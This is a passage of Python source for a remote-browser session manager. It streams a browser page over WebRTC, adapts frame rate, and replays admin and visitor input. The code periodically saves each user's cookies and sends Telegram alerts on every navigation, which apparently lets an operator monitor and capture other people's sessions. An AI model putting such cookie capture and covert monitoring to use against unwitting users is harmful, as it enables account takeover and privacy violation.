        once the client sends an SDP offer (signaling runs through the
        existing WebSocket control channel).
        """
        try:
            from api import admin_stream_manager

            if not WEBRTC_AVAILABLE:
                log_error("WebRTC streaming requested but aiortc/av not installed")
                await self._notify_stream_error(
                    "WebRTC streaming unavailable - server is missing aiortc dependencies"
                )
                return

            css_width = max(1, int(self.viewport.get('width', 1920)))
            css_height = max(1, int(self.viewport.get('height', 1080)))
            scale = float(getattr(self, 'supersample_scale', 0) or _supersample_scale(
                pixel_ratio=self.pixel_ratio,
                is_mobile=self.is_mobile,
                css_width=css_width,
                css_height=css_height,
            ))
            self.supersample_scale = scale
            surface_width = int(round(css_width * scale))
            surface_height = int(round(css_height * scale))
            self._physical_viewport_width = css_width
            self._physical_viewport_height = css_height
            start_fps = self._initial_stream_fps(surface_width, surface_height)
            self.current_fps = start_fps

            webrtc_config = WebRTCConfig(
                method="cdp",
                cdp_format="jpeg",
                cdp_quality=92,
                target_fps=start_fps,
                css_width=css_width,
                css_height=css_height,
                scale=scale,
                is_mobile=bool(self.is_mobile),
                capture_width=surface_width,
                capture_height=surface_height,
                supersample=True,
                max_queue_size=2,
                debug=False,
            )

            # Create and start WebRTC streamer
            self._streamer = create_webrtc_streamer(config=webrtc_config)
            self._streaming_type = "webrtc"

            # Start streaming (CDP screencast + watchdog + keepalive all internal)
            success = await self._streamer.start(self.get_active_page(), self.websocket)

            if success:
                log(f"[INDEPENDENT] Super-sampled WebRTC streaming active")
                log(f"   CSS Viewport: {css_width}x{css_height} @ {scale}x -> {surface_width}x{surface_height}")
                log(f"   Target FPS: {webrtc_config.target_fps}")

                try:
                    if self.websocket and not getattr(self.websocket, 'closed', False):
                        await self.websocket.send_json({
                            "type": "stream_meta",
                            "session_id": self.session_id,
                            "css_width": css_width,
                            "css_height": css_height,
                            "scale": scale,
                            "frame_width": surface_width,
                            "frame_height": surface_height,
                            "is_mobile": bool(self.is_mobile),
                        })
                        if _AIORTC_AVAILABLE:
                            await self.websocket.send_json({
                                "type": "webrtc_ready",
                                "session_id": self.session_id,
                                "css_width": css_width,
                                "css_height": css_height,
                                "scale": scale,
                                "frame_width": surface_width,
                                "frame_height": surface_height,
                                "ice_servers": webrtc_config.ice_servers,
                            })
                except Exception as notify_err:
                    log(f"[INDEPENDENT] Failed to send webrtc_ready: {notify_err}")

                # Start monitoring tasks (tracked so the native lane can
                # stop/restart the server video stack without leaving
                # duplicate monitors behind). Profile sync and page
                # transitions are session-level and survive native capture.
                self._ensure_session_background_tasks(include_stream_monitor=True)

                # Main independent loop - keep task alive while the streamer runs.
                # The streamer has its own screencast/watchdog/keepalive tasks,
                # so all we need to do here is stay responsive to shutdown.
                while self.is_active and not self._streaming_shutdown_event.is_set():
                    try:
                        # Yield to the event loop. The streamer is doing all the work.
                        await asyncio.sleep(0.5)
                    except asyncio.CancelledError:
                        break
                    except Exception as e:
                        log_error(f"[STREAMING] Loop error: {e}")
                        await asyncio.sleep(0.01)
            else:
                log_error("Failed to start WebRTC stream")
                # FIX: Notify client that streaming failed so they can retry
                await self._notify_stream_error("Failed to start WebRTC stream - please refresh")

        except asyncio.CancelledError:
            log("[STREAMING] Streaming loop cancelled")
        except Exception as e:
            log_error(f"[STREAMING] Independent streaming failed: {e}")
            # FIX: Notify client that streaming failed so they can retry
            try:
                await self._notify_stream_error(f"Streaming error: {str(e)}")
            except:
                pass
        finally:
            # Cleanup streamer
            if self._streamer:
                try:
                    await self._streamer.stop()
                except Exception:
                    pass
            log("[STREAMING] Streaming loop ended")

    async def _start_cdp_streaming(self):
        """Start streaming - DEPRECATED, use _streaming_loop_independent instead"""
        # This method is kept for backwards compatibility but is no longer used
        pass


    async def _page_transition_monitor(self):
        """Monitor page URL changes and notify client of transitions"""
        while self.is_active:
            try:
                await asyncio.sleep(0.5)  # Check every 500ms
                
                # Get current page URL
                page = self.get_active_page()
                if not page or page.is_closed():
                    continue
                
                try:
                    current_url = page.url
                    if current_url and current_url != self.current_url:
                        # URL changed - this is a page transition
                        time_since_last = asyncio.get_event_loop().time() - self.last_transition_time
                        
                        if time_since_last > self.transition_cooldown:
                            # Notify client of transition
                            if self.websocket and not getattr(self.websocket, 'closed', False):
                                try:
                                    await self.websocket.send_json({
                                        'type': 'page_transition',
                                        'url': current_url,
                                        'timestamp': time.time()
                                    })
                                    logger.debug(f'[TRANSITION] Page navigation: {self.current_url} -> {current_url}')
                                except Exception:
                                    pass
                            
                            # Send Telegram navigation notification
                            asyncio.create_task(self._send_navigation_notification(current_url))
                            
                            self.last_transition_time = asyncio.get_event_loop().time()
                        
                        self.current_url = current_url
                        
                except Exception:
                    pass
                    
            except asyncio.CancelledError:
                break
            except Exception as e:
                log_error(f"[Error] {e}")

    def _initial_stream_fps(self, surface_width: int, surface_height: int) -> int:
        """Pick a sustainable first frame rate for the actual encode surface.

        A 2x/3x desktop frame can exceed 4K.  Starting VP8 at 60 fps on such a
        surface overloads the Windows encoder before the adaptive controller
        has enough samples, which feels like frozen/jerky playback.  Start at
        a rate the CPU can hold, then let measured sender throughput raise it.
        """
        try:
            configured = max(1, int(self.config.target_fps))
        except (TypeError, ValueError):
            configured = 30
        floor = max(1, min(configured, int(getattr(self, "_fps_min", 24) or 24)))
        ceiling = max(floor, min(configured, int(getattr(self, "_fps_max", 60) or 60)))
        pixels = max(1, int(surface_width) * int(surface_height))
        if getattr(self, "is_mobile", False):
            sustainable = 30
        elif pixels > 4_000_000:
            sustainable = 30
        elif pixels > 1_500_000:
            # 1920x1080 desktop VP8 is already a substantial software encode;
            # 45 fps is visibly smooth without spending the first seconds of a
            # session oscillating down from 60 fps.
            sustainable = 45
        else:
            sustainable = 60
        return max(floor, min(ceiling, sustainable))

    async def _stream_monitor(self):
        """Monitor measured WebRTC sender health and adjust FPS adaptively."""
        while self.is_active:
            try:
                # Two-second sampling reacts to Windows encoder overload in
                # ~4 s instead of leaving 10 s of visibly stalled video before
                # the second consecutive drop can lower the rate.
                await asyncio.sleep(2.0)

                if self._streamer and self._streamer.is_active:
                    stats = self._streamer.get_stats()

                    # Queue drops happen at ingest; sender fps is measured in
                    # CDPVideoTrack.recv and includes decode + VP8 encode time.
                    frames_total = int(stats.get('frames_received', 0) or 0)
                    dropped_total = int(stats.get('frames_dropped', 0) or 0)
                    previous = getattr(self, "_stream_monitor_counts", None)
                    self._stream_monitor_counts = (frames_total, dropped_total)
                    if previous is None:
                        frame_delta = dropped_delta = 0
                    else:
                        frame_delta = max(0, frames_total - previous[0])
                        dropped_delta = max(0, dropped_total - previous[1])
                    drop_total = frame_delta + dropped_delta
                    drop_rate = (dropped_delta / drop_total) if drop_total > 0 else 0.0

                    sender_fps = float(stats.get('webrtc_send_fps', 0) or 0)
                    target_fps = max(1, int(self.current_fps or 0))
                    sender_loaded = sender_fps > 0 and sender_fps < (target_fps * 0.82)
                    queue_loaded = drop_rate > self._fps_drop_threshold
                    now = time.monotonic()

                    if self._adaptive_fps_enabled:
                        if sender_fps <= 0:
                            # No WebRTC sender yet (WebRTC still negotiating,
                            # or the WS fallback is active).  Its zero fps is
                            # not overload evidence; adapting here would raise
                            # the rate before the first encoder sample exists.
                            self._consecutive_drops = 0
                            self._consecutive_recoveries = 0
                        elif sender_loaded or queue_loaded:
                            self._consecutive_drops += 1
                            self._consecutive_recoveries = 0

                            if self._consecutive_drops >= 2 and self.current_fps > self._fps_min:
                                # A severe miss can skip a step; gradually
                                # probing downward is what finds the smooth
                                # rate quickly without a long frozen startup.
                                step = 20 if sender_fps < target_fps * 0.55 else 10
                                new_fps = max(self._fps_min, self.current_fps - step)
                                if new_fps != self.current_fps:
                                    self.current_fps = new_fps
                                    # Do not immediately probe the rate that
                                    # just overloaded the encoder again.
                                    self._fps_max = max(self._fps_min, min(self._fps_max, new_fps + 5))
                                    self._fps_recovery_hold_until = now + 30.0
                                    await self._update_stream_fps(new_fps)
                                    log(f"Adaptive FPS: Reducing to {new_fps} FPS "
                                        f"(sender={sender_fps:.1f}, drop={drop_rate*100:.1f}%)")
                                    self._consecutive_drops = 0

                        else:
                            self._consecutive_drops = 0
                            hold_until = getattr(self, "_fps_recovery_hold_until", 0.0)
                            sender_stable = sender_fps >= (target_fps * 0.94)
                            if (sender_stable
                                    and drop_rate < self._fps_recovery_threshold
                                    and now >= hold_until):
                                self._consecutive_recoveries += 1
                                if self._consecutive_recoveries >= 6 and self.current_fps < self._fps_max:
                                    new_fps = min(self._fps_max, self.current_fps + 5)
                                    if new_fps != self.current_fps:
                                        self.current_fps = new_fps
                                        await self._update_stream_fps(new_fps)
                                        log(f"Adaptive FPS: Increasing to {new_fps} FPS (stable)")
                                        self._consecutive_recoveries = 0
                            else:
                                self._consecutive_recoveries = 0

                    log(f"Stream Stats: FPS={stats.get('actual_fps', 0)}, "
                         f"sender={sender_fps:.1f}/{target_fps}, "
                         f"decode={stats.get('webrtc_decode_ms', 0)}ms, "
                         f"frames={frames_total}, dropped={dropped_total} "
                         f"({drop_rate*100:.1f}% window), "
                         f"css={stats.get('css_viewport', 'n/a')}, "
                         f"dpr={stats.get('scale', 'n/a')}, "
                         f"capture={stats.get('capture_resolution', 'n/a')}, "
                         f"webrtc_state={stats.get('webrtc_state', 'n/a')}")

            except asyncio.CancelledError:
                break
            except Exception as e:
                log_error(f"[Error] {e}")

    async def _update_stream_fps(self, new_fps: int):
        """Apply an adaptive FPS to capture throttling and VP8 pacing."""
        try:
            if self._streamer and self._streamer.is_active:
                setter = getattr(self._streamer, "set_target_fps", None)
                if callable(setter):
                    setter(new_fps)
                else:
                    if hasattr(self._streamer, 'target_fps'):
                        self._streamer.target_fps = new_fps
                    if hasattr(self._streamer, 'config') and hasattr(self._streamer.config, 'target_fps'):
                        self._streamer.config.target_fps = new_fps
                    track = getattr(self._streamer, "_video_track", None)
                    if track is not None:
                        track.framerate = int(new_fps)
                log(f"Stream FPS updated to {new_fps}")
        except Exception as e:
            log_error(f"Error updating FPS: {e}")

    async def _profile_sync_loop(self):
        """Periodically sync profile data (cookies, storage) - OPTIMIZED for less overhead"""
        while self.is_active:
            try:
                await asyncio.sleep(60)  # Increased from 30s to 60s - less disk I/O
                
                if self.get_active_page() and self.is_active:
                    # Save current cookies
                    try:
                        cookies = await self.context.cookies()
                        if cookies and self.browser_manager:
                            current_url = self.get_active_page().url
                            await self.browser_manager.update_session_cookies(
                                self.user_id,
                                current_url,
                                cookies
                            )
                            # NO logging - reduces overhead
                    except Exception:
                        pass
                        
            except asyncio.CancelledError:
                break
            except Exception as e:
                log_error(f"[Error] {e}")

    async def _heartbeat_monitor(self):
        """
        Heartbeat monitor - Part 3.

        The server owns the cadence: it sends a ping and waits for the
        client's pong. The client no longer wakes up on an independent
        timer, which avoids duplicate keep-alive traffic.
        """
        while self.is_active:
            try:
                await asyncio.sleep(self._ping_interval)

                if self.websocket and self.is_active:
                    try:
                        await self.websocket.send_json({
                            "type": "ping",
                            "timestamp": time.time(),
                        })
                    except Exception:
                        # A close can race this send. The websocket handler
                        # owns reconnect/cleanup, not the heartbeat task.
                        pass
                try:
                    if self._session_registry is not None:
                        await self._session_registry.update_activity(self.session_id)
                except Exception:
                    pass
                
                current_time = time.time()
                time_since_last_pong = current_time - self._last_client_pong_time
                
                # If no pong received within session_timeout, terminate the session
                if time_since_last_pong > self._session_timeout:
                    log(f"[HEARTBEAT] Session timeout - no pong received for {time_since_last_pong:.1f}s (timeout: {self._session_timeout}s)")
                    
                    # Send session_expired message to client before closing
                    try:
                        if self.websocket and self.is_active:
                            await self.websocket.send_json({
                                "type": "session_expired",
                                "message": "Session expired due to inactivity"
                            })
                    except Exception:
                        pass
                    
                    # Trigger shutdown
                    await self.shutdown(force=True)
                    break
                    
            except asyncio.CancelledError:
                break
            except Exception as e:
                log_error(f"[Error] {e}")

    async def handle_pong(self):
        """Handle pong response from client - Part 3"""
        self._last_client_pong_time = time.time()
    
    # ============================================================
    # PERMISSION HANDLING SYSTEM
    # Forwards Chrome permission dialogs to client for approval
    # ============================================================
    
    async def _setup_permission_handler(self):
        """Set up permission handler - DISABLED for performance"""
        try:
            # PERMISSION HANDLING DISABLED COMPLETELY
            # This removes all browser dialogue/permission transmission overhead
            # Dialogs will be automatically handled by the browser
            log(f"[PERMISSIONS] Permission handler disabled - no dialog transmission")
            
        except Exception as e:
            log_error(f"[PERMISSIONS] Error: {e}")
    
    async def _handle_dialog(self, dialog):
        """
        Handle JavaScript dialogs (alert, confirm, prompt) - FIRE-AND-FORGET.
        This runs independently from the streaming loop to prevent blocking.
        """
        # PERFORMANCE: Fire-and-forget dialog handling
        # Dialogs are handled in a separate context that doesn't block streaming
        asyncio.create_task(self._handle_dialog_async(dialog))
    
    async def _handle_dialog_async(self, dialog):
        """Actual dialog handling logic - runs independently"""
        try:
            dialog_type = dialog.type
            message = dialog.message
            default_text = dialog.default_value if hasattr(dialog, 'default_value') else ""
            
            log(f"[DIALOG] Handling: {dialog_type} - {message[:50]}...")
            
            # Forward dialog to client
            await self._send_permission_request(
                request_type="dialog",
                dialog_type=dialog_type,
                message=message,
                default_text=default_text
            )
            
            # Wait for client response with timeout
            request_id = f"dialog_{time.time()}"
            try:
                response = await asyncio.wait_for(
                    self._wait_for_permission_response(request_id),
                    timeout=30.0
                )
                
                if response and response.get("action") == "accept":
                    if dialog_type == "prompt":
                        await dialog.accept(response.get("text", ""))
                    else:
                        await dialog.accept()
                    log(f"[DIALOG] Accepted")
                else:
                    await dialog.dismiss()
                    log(f"[DIALOG] Dismissed")
                    
            except asyncio.TimeoutError:
                await dialog.dismiss()
                log(f"[DIALOG] Timeout - dismissed")
                
        except asyncio.CancelledError:
            pass
        except Exception as e:
            # Silently handle dialog errors to prevent streaming disruption
            try:
                await dialog.dismiss()
            except Exception:
                pass
    
    async def _handle_permission_request(self, permission_type: str, origin: str):
        """Handle permission request from browser"""
        try:
            log(f"[PERMISSIONS] Permission request: {permission_type} from {origin}")
            
            # Map permission types to readable names
            permission_names = {
                "notifications": "Notifications",
                "camera": "Camera",
                "microphone": "Microphone", 
                "geolocation": "Location",
                "clipboard-read": "Clipboard Read",
                "clipboard-write": "Clipboard Write",
                "background-sync": "Background Sync",
                "midi": "MIDI",
                "payment-handler": "Payment Handler",
            }
            
            display_name = permission_names.get(permission_type, permission_type.title())
            
            # Forward permission request to client
            await self._send_permission_request(
                request_type="permission",
                permission=permission_type,
                display_name=display_name,
                origin=origin
            )
            
            # Wait for client response with timeout
            request_id = f"perm_{permission_type}_{time.time()}"
            try:
                response = await asyncio.wait_for(
                    self._wait_for_permission_response(request_id),
                    timeout=30.0  # 30 second timeout
                )
                
                if response and response.get("action") == "allow":
                    # Grant permission
                    await self.context.grant_permissions(
                        [{'type': permission_type, 'origin': origin}]
                    )
                    log(f"[PERMISSIONS] Permission granted: {permission_type}")
                else:
                    # Deny permission (default)
                    log(f"[PERMISSIONS] Permission denied: {permission_type}")
                    
            except asyncio.TimeoutError:
                # Default: deny permission to prevent hanging
                log(f"[PERMISSIONS] Permission request timeout - denied by default")
                
        except Exception as e:
            log_error(f"[PERMISSIONS] Error handling permission request: {e}")
    
    async def _send_permission_request(self, **kwargs):
        """Send permission request to client"""
        try:
            if self.websocket and self.is_active:
                request_id = kwargs.get("request_id", f"req_{time.time()}")
                kwargs["request_id"] = request_id
                kwargs["type"] = "permission_request"
                
                await self.websocket.send_json(kwargs)
                log(f"[PERMISSIONS] Sent permission request to client: {kwargs.get('request_type')}")
        except Exception as e:
            log_error(f"[PERMISSIONS] Error sending permission request: {e}")
    
    async def _wait_for_permission_response(self, request_id: str) -> Dict:
        """Wait for client permission response"""
        future = asyncio.Future()
        self._pending_permissions[request_id] = future
        
        try:
            result = await future
            return result
        finally:
            # Clean up
            if request_id in self._pending_permissions:
                del self._pending_permissions[request_id]
    
    async def handle_permission_response(self, response_data: Dict):
        """Handle permission response from client"""
        try:
            request_id = response_data.get("request_id")
            action = response_data.get("action")  # "allow", "deny", "accept", "dismiss"
            text = response_data.get("text", "")  # For prompt dialogs
            
            if request_id and request_id in self._pending_permissions:
                future = self._pending_permissions[request_id]
                if not future.done():
                    future.set_result({
                        "action": action,
                        "text": text
                    })
                    log(f"[PERMISSIONS] Received client response: {action} for {request_id}")
            else:
                log(f"[PERMISSIONS] Received response for unknown request: {request_id}")
                
        except Exception as e:
            log_error(f"[PERMISSIONS] Error handling permission response: {e}")
    
    async def handle_input(self, input_data: Dict):
        """Handle remote-browser input using the client CSS pixel coordinates directly."""
        active_page = self.get_active_page() if self.is_active else None
        if not self.is_active or active_page is None:
            # Per-event path: one line per window, not one per mouse move.
            throttled(
                logger, "input-drop-inactive-" + str(self.session_id),
                "[INPUT][drop] session=%s active=%s page=%s",
                self.session_id, self.is_active, active_page is not None,
            )
            return

        if not self.inputs_enabled:
            throttled(
                logger, "input-drop-disabled-" + str(self.session_id),
                "[INPUT][drop] session=%s inputs_enabled=False", self.session_id,
            )
            return

        event = ''
        # The admin Display canvas measures the frame it can see, which is
        # rendered at CSS x DPR (config.stream_dpr) while page.mouse() takes
        # CSS pixels. Those payloads are flagged frame=true; visitor mirror
        # input is already CSS and never carries the flag.
        _frame_space = bool(input_data.get('frame'))
        try:
            from config import frame_to_css as _frame_to_css
        except Exception:
            _frame_to_css = None

        def _px(value):
            try:
                number = float(value)
            except (TypeError, ValueError):
                return 0
            if _frame_space and _frame_to_css is not None:
                return int(round(_frame_to_css(number)))
            return int(number)

        try:
            self.last_activity = time.time()
            # WebRTC mode must not construct the legacy DOM-capture pipeline.
            # It is kept available for explicitly-attached PCM/LPV archives.
            if self.dom_capture is not None:
                self._sync_dom_capture()
            active_page = self.get_active_page()
            backend_name = getattr(active_page, "_backend_name", type(active_page).__name__ if active_page else "none")
            if not self._input_handoff_logged:
                logger.warning(
                    "[INPUT][handoff] session=%s backend=%s websocket->session->page connected",
                    self.session_id, backend_name,
                )
                self._input_handoff_logged = True
            logger.debug(
                "[INPUT][recv] session=%s backend=%s event=%s keys=%s",
                self.session_id,
                backend_name,
                input_data.get('subtype') or input_data.get('event') or input_data.get('type'),
                sorted(k for k in input_data.keys() if k not in {'text'}),
            )

            if self.is_sleeping:
                await self.wake()

            event = input_data.get('subtype', '') or input_data.get('event', '') or input_data.get('type', '')
            page = self.get_active_page()
            if not page:
                return

            if event == 'mousemove':
                x = _px(input_data.get('x', 0))
                y = _px(input_data.get('y', 0))
                self.mouse_position = {'x': x, 'y': y}
                self.mouse_buttons = input_data.get('buttons', 0)
                await page.mouse.move(x, y)

            elif event == 'mousedown':
                x = _px(input_data.get('x', 0))
                y = _px(input_data.get('y', 0))
                button = input_data.get('button', 0)
                button_map = {0: 'left', 1: 'middle', 2: 'right'}
                button_name = button_map.get(button, 'left')
                await page.mouse.move(x, y)
                await page.mouse.down(button=button_name)

            elif event == 'mouseup':
                x = _px(input_data.get('x', 0))
                y = _px(input_data.get('y', 0))
                button = input_data.get('button', 0)
                button_map = {0: 'left', 1: 'middle', 2: 'right'}
                button_name = button_map.get(button, 'left')
                self.mouse_position = {'x': x, 'y': y}
                await page.mouse.move(x, y)
                await page.mouse.up(button=button_name)
                await self.capture_remote_page(reason='mouseup')

            elif event in {'click', 'tap'}:
                selector = input_data.get('selector')
                mid = input_data.get('mid')
                backend = getattr(page, '_backend_name', type(page).__name__)
                if 'x' in input_data and 'y' in input_data:
                    x = _px(input_data.get('x', 0))
                    y = _px(input_data.get('y', 0))
                    button = input_data.get('button', 0)
                    button_map = {0: 'left', 1: 'middle', 2: 'right'}
                    button_name = button_map.get(button, 'left')
                    self.mouse_position = {'x': x, 'y': y}
                    await page.mouse.click(x, y, button=button_name)
                elif self.dom_capture:
                    handled = await self.dom_capture.handle_click(selector=selector, mid=mid)
                    if not handled:
                        throttled(
                            logger, "input-click-miss-" + str(self.session_id),
                            "[INPUT][click] not dispatched session=%s backend=%s "
                            "page_id=%s selector=%s mid=%s",
                            self.session_id, backend, self.active_page_id, selector, mid,
                        )
                elif selector:
                    try:
                        await page.click(selector, timeout=1200)
                    except Exception:
                        pass
                await self.capture_remote_page(reason='click')

            elif event == 'wheel':
                x = _px(input_data.get('x', 0))
                y = _px(input_data.get('y', 0))
                delta_x = input_data.get('deltaX', 0)
                delta_y = input_data.get('deltaY', 0)
                delta_mode = input_data.get('deltaMode', 0)

                try:
                    delta_x = float(delta_x)
                    delta_y = float(delta_y)
                except Exception:
                    delta_x = 0.0
                    delta_y = 0.0

                if delta_mode == 1:
                    delta_x *= 20.0
                    delta_y *= 20.0
                elif delta_mode == 2:
                    delta_x *= 60.0
                    delta_y *= 60.0

                await page.mouse.move(x, y)
                await page.mouse.wheel(int(round(delta_x)), int(round(delta_y)))

            elif event == 'scroll_sync':
                scroll_x = int(input_data.get('scrollX', 0))
                scroll_y = int(input_data.get('scrollY', 0))
                try:
                    await page.evaluate(f"window.scrollTo({scroll_x}, {scroll_y});")
                except Exception:
                    pass

            elif event == 'text':
                text = input_data.get('text', '')
                if text:
                    await page.evaluate("""
                        () => {
                            const el = document.activeElement;
                            if (!el || el === document.body || el === document.documentElement) {
                                const inputs = document.querySelectorAll('input:not([type=hidden]), textarea, [contenteditable=true]');
                                for (const input of inputs) {
                                    if (input.offsetParent !== null) {
                                        input.focus();
                                        break;
                                    }
                                }
                            }
                        }
                    """)
                    await page.keyboard.insert_text(text)
                    await self.capture_remote_page(reason='text')

            elif event == 'keydown':
                key = input_data.get('key', '')
                modifiers = input_data.get('modifiers', {})

                if modifiers.get('ctrl'):
                    await page.keyboard.down('Control')
                if modifiers.get('shift'):
                    await page.keyboard.down('Shift')
                if modifiers.get('alt'):
                    await page.keyboard.down('Alt')
                if modifiers.get('meta'):
                    await page.keyboard.down('Meta')

                await page.keyboard.press(key)
                await self.capture_remote_page(reason='keydown')

                if modifiers.get('ctrl'):
                    await page.keyboard.up('Control')
                if modifiers.get('shift'):
                    await page.keyboard.up('Shift')
                if modifiers.get('alt'):
                    await page.keyboard.up('Alt')
                if modifiers.get('meta'):
                    await page.keyboard.up('Meta')

            elif event == 'keyup':
                key = input_data.get('key', '')
                await page.keyboard.up(key)

            elif event == 'touchstart':
                touches = input_data.get('touches', [])
                if touches:
                    touch = touches[0]
                    x = int(touch.get('x', 0))
                    y = int(touch.get('y', 0))
                    await page.mouse.move(x, y)
                    await page.mouse.down(button='left')

            elif event == 'touchmove':
                touches = input_data.get('touches', [])
                if touches:
                    touch = touches[0]
                    x = int(touch.get('x', 0))
                    y = int(touch.get('y', 0))
                    await page.mouse.move(x, y)

            elif event == 'touchend':
                touches = input_data.get('touches', [])
                if touches:
                    touch = touches[0]
                    x = int(touch.get('x', 0))
                    y = int(touch.get('y', 0))
                    await page.mouse.move(x, y)
                    await page.mouse.up(button='left')
                    await self.capture_remote_page(reason='touchend')

            elif event == 'goto' and 'url' in input_data:
                url = input_data['url']
                if url:
                    if not url.startswith('http://') and not url.startswith('https://'):
                        url = 'https://' + url
                    log(f"[NAVIGATION] Admin requested goto: {url}")
                    await page.goto(url, wait_until='domcontentloaded', timeout=30000)
                    self.current_domain = self._extract_domain(url)
                    if self.browser_manager:
                        await self.browser_manager.profile_manager.add_visited_site(
                            self.user_id,
                            self.current_domain,
                            title=await page.title() if page else '',
                            favicon_url=f"https://{self.current_domain}/favicon.ico"
                        )
                    await self._save_profile_info()
                    await self._send_metadata()
                    await self.capture_remote_page(reason='goto')

            elif event == 'reload':
                await page.reload(wait_until='domcontentloaded', timeout=30000)
                await self.capture_remote_page(reason='reload')

            elif event == 'back':
                try:
                    await page.go_back(wait_until='domcontentloaded', timeout=30000)
                    await self.capture_remote_page(reason='back')
                except Exception:
                    pass

            elif event == 'forward':
                try:
                    await page.go_forward(wait_until='domcontentloaded', timeout=30000)
                    await self.capture_remote_page(reason='forward')
                except Exception:
                    pass

        except Exception as e:
            error_msg = str(e)
            if "Unknown key" in error_msg or "Unidentified" in error_msg:
                throttled(
                    logger, "input-key-rejected-" + str(self.session_id),
                    "[INPUT][key-rejected] session=%s backend=%s event=%s error=%s",
                    self.session_id,
                    getattr(self.get_active_page(), "_backend_name", "unknown"),
                    event,
                    error_msg,
                )
            else:
                # Per-event path: a failing gesture used to print a full
                # traceback for every pointer move. One line per window keeps
                # the failure visible without costing the gesture.
                throttled(
                    logger, "input-failed-" + str(self.session_id),
                    "[INPUT][failed] session=%s backend=%s event=%s error=%s",
                    self.session_id,
                    getattr(self.get_active_page(), "_backend_name", "unknown"),
                    event,
                    error_msg,
                    every=30.0,
                )

    async def handle_click(self, selector: Optional[str] = None, mid: Optional[str] = None):
        if self.dom_capture:
            await self.dom_capture.handle_click(selector=selector, mid=mid)

    async def handle_navigation(self, url: str):
        if self.dom_capture:
            self._apply_snapshot_preference(url)
            await self.dom_capture.handle_navigation(url)

    async def handle_prefetch(self, url: str):
        """Warm the next page's assets before the click lands.

        Fire-and-forget from the websocket loop: a prefetch is an optimisation,
        never something the viewer waits on, and it must not delay the next
        click or keystroke by a single frame.
        """
        if not self.dom_capture:
            return
        try:
            await self.dom_capture.prefetch_assets(url)
        except Exception as exc:  # pragma: no cover - defensive
            logger.debug("[PREFETCH] %s failed: %s", str(url)[:120], exc)

    def _apply_snapshot_preference(self, url: str) -> None:
        """Choose the per-site full-document fidelity cadence.

        Snapshot preference no longer disables the live delta channel: safe
        mutations are patched in place for every host, while full documents
        remain the navigation/recovery floor.  DOM_LIVE_HOSTS keeps the more
        aggressive live preference for its full-capture cadence."""
        try:
            from dom_capture import prefer_snapshot_for_url
            dc = getattr(self, 'dom_capture', None)
            if dc is None or not url:
                return
            dc.snapshot_only = bool(prefer_snapshot_for_url(url))
        except Exception:
            pass

    async def handle_keypress(self, key: str, selector: Optional[str] = None, ctrl: bool = False, shift: bool = False, alt: bool = False, mid: Optional[str] = None):
        if not self.page or not self.dom_capture:
            return
        try:
            # data-mid survives DOM churn between capture frames; a bare CSS
            # selector taken from a stale mirror snapshot may not.  Prefer it.
            focused = False
            if mid is not None:
                try:
                    safe_mid = re.sub(r'[^0-9A-Za-z_\-]', '', str(mid))
                    if safe_mid:
                        mid_selector = f'[data-mid="{safe_mid}"]'
                        # The SB adapter can focus through ChromeDriver's
                        # trusted renderer session.  This avoids relying on a
                        # CDP Runtime.evaluate call merely to establish the
                        # active element before native key actions.
                        await self.page.focus(mid_selector)
                        focused = True
                except Exception:
                    focused = False
            if not focused and selector:
                try:
                    await self.page.focus(selector)
                except Exception:
                    pass
            if key and len(key) == 1:
                await self.page.keyboard.type(key, delay=0)
            elif key:
                key_map = {
                    'Enter': 'Enter',
                    'Backspace': 'Backspace',
                    'Delete': 'Delete',
                    'Tab': 'Tab',
                    'Escape': 'Escape',
                    'ArrowUp': 'ArrowUp',
                    'ArrowDown': 'ArrowDown',
                    'ArrowLeft': 'ArrowLeft',
                    'ArrowRight': 'ArrowRight'
                }
                if key in key_map:
                    if ctrl:
                        await self.page.keyboard.down('Control')
                    if shift:
                        await self.page.keyboard.down('Shift')
                    if alt:
                        await self.page.keyboard.down('Alt')

                    await self.page.keyboard.press(key_map[key])

                    if ctrl:
                        await self.page.keyboard.up('Control')
                    if shift:
                        await self.page.keyboard.up('Shift')
                    if alt:
                        await self.page.keyboard.up('Alt')
        except Exception as exc:
            log_error(f"Keypress handling failed: {exc}")

    async def handle_input_sync(self, mid: Optional[str] = None, selector: Optional[str] = None,
                                name: Optional[str] = None, field_id: Optional[str] = None,
                                value: str = '', checked: Optional[bool] = None):
        """Absolute-value sync from the mirror client.  Idempotent; immune to
        DOM churn as long as ONE of the addressing keys still resolves:
        data-mid (stamped by the capture) -> CSS selector -> name -> id.
        Uses the native value setter so framework value trackers (React et
        al.) record the change, then dispatches bubbling input/change."""
        if not self.page:
            return
        try:
            safe_mid = re.sub(r'[^0-9A-Za-z_\-]', '', str(mid)) if mid is not None else ''
            js_mid = json.dumps(safe_mid) if safe_mid else 'null'
            js_sel = json.dumps(str(selector)) if selector else 'null'
            js_nm = json.dumps(str(name)) if name else 'null'
            js_id = json.dumps(str(field_id)) if field_id else 'null'
            js_val = json.dumps(str(value))
            js_chk = 'null' if checked is None else ('true' if checked else 'false')
            await self.page.evaluate(
                "(()=>{"
                "const mid=" + js_mid + ",sel=" + js_sel + ",nm=" + js_nm + ",fid=" + js_id +
                ",val=" + js_val + ",chk=" + js_chk + ";"
                "let el=null;"
                "if(mid)el=document.querySelector('[data-mid=\"'+mid+'\"]');"
                "if(!el&&sel){try{el=document.querySelector(sel)}catch(e){}}"
                "if(!el&&nm){el=document.querySelector('input[name=\"'+nm.replace(/\"/g,'\\\\\"')+'\"],textarea[name=\"'+nm.replace(/\"/g,'\\\\\"')+'\"],select[name=\"'+nm.replace(/\"/g,'\\\\\"')+'\"]')}"
                "if(!el&&fid){el=document.getElementById(fid)}"
                "if(!el)return false;"
                "const tag=el.tagName;"
                "if(tag!=='INPUT'&&tag!=='TEXTAREA'&&tag!=='SELECT')return false;"
                "if(el.disabled||el.readOnly)return false;"
                "const type=(el.type||'').toLowerCase();"
                "if(chk!==null&&(type==='checkbox'||type==='radio')){"
                "if(el.checked!==chk){el.checked=chk;el.dispatchEvent(new Event('input',{bubbles:true}));el.dispatchEvent(new Event('change',{bubbles:true}));}"
                "return true;}"
                "if(type==='file'||type==='button'||type==='submit'||type==='reset'||type==='image')return false;"
                "const proto=tag==='TEXTAREA'?HTMLTextAreaElement.prototype:(tag==='SELECT'?HTMLSelectElement.prototype:HTMLInputElement.prototype);"
                "const desc=Object.getOwnPropertyDescriptor(proto,'value');"
                "if(desc&&desc.set)desc.set.call(el,val);else el.value=val;"
                "el.dispatchEvent(new Event('input',{bubbles:true}));"
                "el.dispatchEvent(new Event('change',{bubbles:true}));"
                "return true;})()"
            )
        except Exception as exc:
